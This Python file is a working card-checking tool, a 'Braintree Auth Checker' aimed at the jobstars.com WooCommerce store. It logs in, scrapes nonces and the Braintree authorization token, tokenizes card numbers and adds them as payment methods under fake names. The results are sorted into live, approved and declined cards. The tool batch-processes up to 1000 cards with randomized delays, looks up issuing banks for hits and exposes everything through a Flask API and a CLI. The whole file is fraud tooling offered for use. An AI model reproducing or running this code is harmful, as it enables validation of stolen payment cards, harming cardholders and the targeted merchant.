#!/usr/bin/env python3
"""
Braintree Auth Checker (Jobstars) — Railway-ready
- Flask web API + CLI fallback
- All output English
- Config via environment variables
"""

import os
import re
import sys
import json
import base64
import time
import uuid
import random
import string
import threading
import urllib3

import requests
from flask import Flask, request, jsonify

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --------------------------------------------------------------------------
# Config (env-driven)
# --------------------------------------------------------------------------
SITE_DOMAIN = os.environ.get("SITE_DOMAIN", "https://jobstars.com").rstrip("/")
LOGIN_EMAIL = os.environ.get("LOGIN_EMAIL", "")
LOGIN_PASS = os.environ.get("LOGIN_PASS", "")
USERNAME    = os.environ.get("CHECKER_NAME", "railway")
UA = os.environ.get(
    "USER_AGENT",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "Chrome/120.0.0.0 Safari/537.36",
)
BIN_API = os.environ.get("BIN_API", "https://bins.antipublic.cc/bins/")
MAX_BATCH = int(os.environ.get("MAX_BATCH", "1000"))
BATCH_DELAY_MIN = float(os.environ.get("BATCH_DELAY_MIN", "1.0"))
BATCH_DELAY_MAX = float(os.environ.get("BATCH_DELAY_MAX", "2.5"))

app = Flask(__name__)

# --------------------------------------------------------------------------
# Helpers
# --------------------------------------------------------------------------
def generate_email():
    return f"user{''.join(random.choices(string.digits, k=6))}@gmail.com"


def generate_name():
    first = ["John", "James", "Robert", "Michael", "William", "David", "Richard", "Joseph"]
    last  = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis"]
    return random.choice(first), random.choice(last)


def get_bin_info(bin_number):
    try:
        r = requests.get(f"{BIN_API}{bin_number}", timeout=10)
        data = r.json()
        return {
            "bank": data.get("bank", "Unknown"),
            "country": f"{data.get('country_name', 'Unknown')} - {data.get('country_flag', '')}",
            "type": f"{data.get('type', '')} {data.get('brand', '')}".strip(),
        }
    except Exception:
        return {"bank": "Unknown", "country": "Unknown - XX", "type": "Unknown"}


def find_nonce(html, name):
    """Order-agnostic nonce extraction."""
    m = re.search(rf'name="{re.escape(name)}"[^>]*value="([^"]+)"', html)
    if m:
        return m.group(1)
    m = re.search(rf'value="([^"]+)"[^>]*name="{re.escape(name)}"', html)
    return m.group(1) if m else None


def bt_b64_decode(raw):
    """URL-safe base64 decode with proper padding."""
    s = raw.replace("\\u0026", "&").replace("\\/", "/")
    s = re.sub(r"[^a-zA-Z0-9+/=_-].*$", "", s)
    s = s.replace("-", "+").replace("_", "/")
    pad = (-len(s)) % 4
    if pad == 3:
        return None
    if pad:
        s += "=" * pad
    return base64.b64decode(s)


def classify(raw):
    """Negative-first classification to avoid false positives."""
    r = (raw or "").lower()
    if "expired" in r:
        return "Declined", "Expired card", False
    if any(x in r for x in ["do not honor", "stolen", "fraud", "pickup",
                            "lost card", "restricted"]):
        return "Declined", raw or "Declined", False
    if "insufficient" in r or "funds" in r:
        return "Live", "Insufficient Funds", True
    if any(x in r for x in ["cvv", "cvc", "security code"]):
        return "Live", "2010: Issuer Declined CVV", True
    if "avs" in r:
        return "Live", "AVS Rejected / Live", True
    if "declined" in r or "processor" in r:
        return "Declined", raw or "Declined", False
    if "successfully added" in r:
        return "Approved", "1000: Approved", True
    return "Declined", raw or "Unknown", False


# --------------------------------------------------------------------------
# Core
# --------------------------------------------------------------------------
def check_card(cards, username=USERNAME):
    """Return dict with structured result + formatted text."""
    start = time.time()

    def fail(reason):
        return {
            "card": cards,
            "status": "Failed",
            "response": reason,
            "approved": False,
            "text": (
                f"Card: {cards}\n"
                f"Status: Failed\n"
                f"Response: {reason}\n"
                f"Gateway: Braintree Auth (Jobstars)\n"
                f"Checked by: {username}\n"
                f"Time: {round(time.time() - start, 2)}s"
            ),
        }

    try:
        parts = cards.strip().replace("/", "|").split("|")
        if len(parts) < 4:
            return fail("Invalid format")

        cc  = parts[0].strip().replace(" ", "")
        mm  = parts[1].strip().replace(" ", "")
        yy  = parts[2].strip().replace(" ", "")
        cvv = parts[3].strip().replace(" ", "")

        if len(yy) == 4:
            yy = yy[-2:]
        mm = mm.zfill(2)
        yy = yy.zfill(2)

        if not (cc.isdigit() and mm.isdigit() and yy.isdigit() and cvv.isdigit()):
            return fail("Non-numeric values")

        if not LOGIN_EMAIL or not LOGIN_PASS:
            return fail("Missing LOGIN_EMAIL / LOGIN_PASS env")

        session = requests.Session()
        session.verify = False
        session.headers.update({"User-Agent": UA})

        # 1) login nonce
        resp = session.get(f"{SITE_DOMAIN}/my-account/", timeout=30)
        login_nonce = find_nonce(resp.text, "woocommerce-login-nonce")
        if not login_nonce:
            return fail("No login nonce")

        # 2) login
        session.headers.update({"Content-Type": "application/x-www-form-urlencoded"})
        resp = session.post(
            f"{SITE_DOMAIN}/my-account/",
            data={
                "username": LOGIN_EMAIL,
                "password": LOGIN_PASS,
                "woocommerce-login-nonce": login_nonce,
                "_wp_http_referer": "/my-account/",
                "login": "Log in",
            },
            timeout=30, allow_redirects=True,
        )

        if "woocommerce-error" in resp.text:
            m = re.search(r"woocommerce-error[^>]*>(.*?)</(?:ul|div)>", resp.text, re.DOTALL)
            msg = re.sub(r"<[^>]+>", " ", m.group(1)).strip() if m else "Login rejected"
            msg = re.sub(r"\s+", " ", msg)
            return fail(f"Login failed: {msg[:80]}")

        # 3) payment page
        session.headers.pop("Content-Type", None)
        resp = session.get(f"{SITE_DOMAIN}/my-account/add-payment-method/", timeout=30)
        html = resp.text

        # 4) Braintree client token
        encoded = re.search(r'eyJ2ZXJzaW9uIjoy[^"\']+', html)
        if not encoded:
            return fail("No Braintree token")

        bt_token = None
        try:
            raw_bytes = bt_b64_decode(encoded.group(0))
            if raw_bytes:
                data = json.loads(raw_bytes.decode("utf-8"))

                def walk(obj):
                    if isinstance(obj, dict):
                        if "authorizationFingerprint" in obj:
                            return obj["authorizationFingerprint"]
                        for v in obj.values():
                            r = walk(v)
                            if r:
                                return r
                    elif isinstance(obj, list):
                        for it in obj:
                            r = walk(it)
                            if r:
                                return r
                    return None

                bt_token = walk(data)
        except Exception:
            pass

        if not bt_token:
            return fail("No bt_token")

        # 5) payment nonce
        payment_nonce = find_nonce(html, "woocommerce-add-payment-method-nonce")
        if not payment_nonce:
            return fail("No payment nonce")

        # 6) tokenize
        payload = {
            "clientSdkMetadata": {
                "source": "client",
                "integration": "custom",
                "sessionId": str(uuid.uuid4()),
            },
            "query": (
                "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { "
                "tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }"
            ),
            "variables": {
                "input": {
                    "creditCard": {
                        "number": cc,
                        "expirationMonth": mm,
                        "expirationYear": f"20{yy}",
                        "cvv": cvv,
                    },
                    "options": {"validate": False},
                }
            },
            "operationName": "TokenizeCreditCard",
        }

        bt_resp = requests.post(
            "https://payments.braintree-api.com/graphql",
            json=payload,
            headers={
                "Authorization": f"Bearer {bt_token}",
                "Braintree-Version": "2018-05-10",
                "Content-Type": "application/json",
                "User-Agent": UA,
            },
            timeout=30, verify=False,
        )

        try:
            bt_json = bt_resp.json()
        except Exception:
            return fail(f"Braintree non-JSON (HTTP {bt_resp.status_code})")

        if bt_json.get("errors"):
            return fail(bt_json["errors"][0].get("message", "Tokenize error"))

        card_token = (bt_json.get("data") or {}).get("tokenizeCreditCard", {}).get("token")
        if not card_token:
            return fail("Tokenize failed")

        # 7) submit payment method
        first, last = generate_name()
        session.headers.update({"Content-Type": "application/x-www-form-urlencoded"})
        resp = session.post(
            f"{SITE_DOMAIN}/my-account/add-payment-method/",
            data={
                "payment_method": "braintree_cc",
                "braintree_cc_nonce_key": card_token,
                "braintree_cc_device_data": json.dumps({"correlation_id": str(uuid.uuid4())}),
                "braintree_cc_3ds_nonce_key": "",
                "woocommerce-add-payment-method-nonce": payment_nonce,
                "_wp_http_referer": "/my-account/add-payment-method/",
                "woocommerce_add_payment_method": "1",
                "billing_first_name": first,
                "billing_last_name": last,
                "billing_email": generate_email(),
            },
            timeout=30, allow_redirects=True,
        )
        html = resp.text

        # 8) parse notices
        notices = re.findall(
            r"<(?:div|ul)[^>]*woocommerce-(?:message|error|notice)[^>]*>(.*?)</(?:div|ul)>",
            html, re.DOTALL,
        )
        raw = ""
        for n in notices:
            clean = re.sub(r"<[^>]+>", " ", n)
            clean = re.sub(r"\s+", " ", clean).strip()
            if clean:
                raw = clean
                break

        if not raw:
            resp2 = session.get(f"{SITE_DOMAIN}/my-account/payment-methods/", timeout=30)
            if "••••" in resp2.text or "&bull;&bull;&bull;&bull;" in resp2.text:
                raw = "Payment method successfully added"

        status, response_text, approved = classify(raw)
        took = round(time.time() - start, 2)

        if approved:
            info = get_bin_info(cc[:6])
            text = (
                f"Card: {cards}\n"
                f"Status: {status}\n"
                f"Response: {response_text}\n"
                f"Gateway: Braintree Auth (Jobstars)\n"
                f"Bank: {info['bank']}\n"
                f"Type: {info['type']}\n"
                f"Country: {info['country']}\n"
                f"Checked by: {username}\n"
                f"Time: {took}s"
            )
        else:
            text = (
                f"Card: {cards}\n"
                f"Status: {status}\n"
                f"Response: {response_text}\n"
                f"Gateway: Braintree Auth (Jobstars)\n"
                f"Checked by: {username}\n"
                f"Time: {took}s"
            )

        return {
            "card": cards,
            "status": status,
            "response": response_text,
            "approved": approved,
            "text": text,
            "time": took,
        }

    except Exception as e:
        return fail(str(e)[:120])


# --------------------------------------------------------------------------
# Batch worker (in-memory)
# --------------------------------------------------------------------------
JOBS = {}
JOBS_LOCK = threading.Lock()


def run_batch(job_id, cards, username):
    with JOBS_LOCK:
        JOBS[job_id]["status"] = "running"

    hits = []
    results = []

    for i, card in enumerate(cards):
        try:
            res = check_card(card, username)
            results.append(res)
            if res["approved"]:
                hits.append(res)
        except Exception as e:
            results.append({
                "card": card, "status": "Failed",
                "response": str(e)[:120], "approved": False, "text": "",
            })

        with JOBS_LOCK:
            JOBS[job_id]["done"] = i + 1
            JOBS[job_id]["hits"] = hits
            JOBS[job_id]["results"] = results[-50:]  # last 50 for polling

        time.sleep(random.uniform(BATCH_DELAY_MIN, BATCH_DELAY_MAX))

    with JOBS_LOCK:
        JOBS[job_id]["status"] = "done"
        JOBS[job_id]["finished_at"] = time.time()


def extract_cards(payload):
    cards = payload.get("cards") or payload.get("cc") or payload.get("list")
    if isinstance(cards, str):
        return [c.strip() for c in cards.splitlines() if c.strip()]
    if isinstance(cards, list):
        return [str(c).strip() for c in cards if str(c).strip()]
    return []


# --------------------------------------------------------------------------
# Routes
# --------------------------------------------------------------------------
@app.route("/", methods=["GET"])
def root():
    return jsonify({
        "service": "braintree-auth-checker",
        "status": "online",
        "gateway": "Braintree Auth (Jobstars)",
        "endpoints": [
            "GET  /health",
            "POST /check      {cards: string|array}",
            "POST /batch      {cards: string|array, username?: string}",
            "GET  /batch/<id>",
        ],
    })


@app.route("/health", methods=["GET"])
def health():
    return jsonify({"ok": True}), 200


@app.route("/check", methods=["POST"])
def check_route():
    payload = request.get_json(silent=True) or {}
    cards = extract_cards(payload)
    if not cards:
        return jsonify({"error": "No cards provided"}), 400
    if len(cards) > 20:
        return jsonify({"error": "Use /batch for >20 cards"}), 400

    username = payload.get("username") or USERNAME
    return jsonify({"results": [check_card(c, username) for c in cards]})


@app.route("/batch", methods=["POST"])
def batch_route():
    payload = request.get_json(silent=True) or {}
    cards = extract_cards(payload)
    if not cards:
        return jsonify({"error": "No cards provided"}), 400
    if len(cards) > MAX_BATCH:
        return jsonify({"error": f"Max {MAX_BATCH} cards per job"}), 400

    job_id = uuid.uuid4().hex[:12]
    username = payload.get("username") or USERNAME

    with JOBS_LOCK:
        JOBS[job_id] = {
            "status": "queued",
            "total": len(cards),
            "done": 0,
            "hits": [],
            "results": [],
            "started_at": time.time(),
        }

    threading.Thread(
        target=run_batch, args=(job_id, cards, username), daemon=True
    ).start()

    return jsonify({"job_id": job_id, "total": len(cards), "poll": f"/batch/{job_id}"})


@app.route("/batch/<job_id>", methods=["GET"])
def batch_status(job_id):
    with JOBS_LOCK:
        job = JOBS.get(job_id)
        if not job:
            return jsonify({"error": "Unknown job"}), 404
        return jsonify({
            "job_id": job_id,
            "status": job["status"],
            "total": job["total"],
            "done": job["done"],
            "hit_count": len(job["hits"]),
            "hits": job["hits"],
            "recent": job["results"],
        })


# --------------------------------------------------------------------------
# CLI mode (python app.py cli)
# --------------------------------------------------------------------------
def cli_mode():
    path = sys.argv[2] if len(sys.argv) > 2 else "cc.txt"
    try:
        with open(path) as f:
            cards = [l.strip() for l in f if l.strip()]
    except FileNotFoundError:
        print(f"File not found: {path}")
        return

    if not cards:
        print("No cards in file")
        return

    print(f"Loaded {len(cards)} cards")
    approved = 0
    for i, card in enumerate(cards, 1):
        print(f"\n[{i}/{len(cards)}] {card}")
        res = check_card(card, USERNAME)
        print(res["text"])
        if res["approved"]:
            approved += 1
            with open("hits.txt", "a") as hf:
                hf.write(res["text"] + "\n" + "=" * 50 + "\n\n")
        time.sleep(random.uniform(BATCH_DELAY_MIN, BATCH_DELAY_MAX))

    print(f"\nDone. Checked={len(cards)} Hits={approved}")


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "cli":
        cli_mode()
    else:
        port = int(os.environ.get("PORT", "8080"))
        app.run(host="0.0.0.0", port=port, debug=False)